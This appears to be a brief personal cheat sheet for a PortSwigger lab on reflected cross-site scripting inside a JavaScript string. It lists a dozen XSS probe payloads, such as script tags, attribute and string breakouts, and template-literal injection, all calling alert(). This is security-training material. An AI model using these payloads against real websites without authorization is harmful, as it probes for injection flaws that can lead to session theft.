**Common Attack Commands**

Reflected XSS into a Javscript

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded

<script>alert(2)</script>


<b>spider</b>

"><script>alert(22)</script>//

"onload=alert(3)>

';alert(22);//

<script>alert(22)</script>

'${alert(22)}

x = 'someone\\'s name'

\';alert(22);//


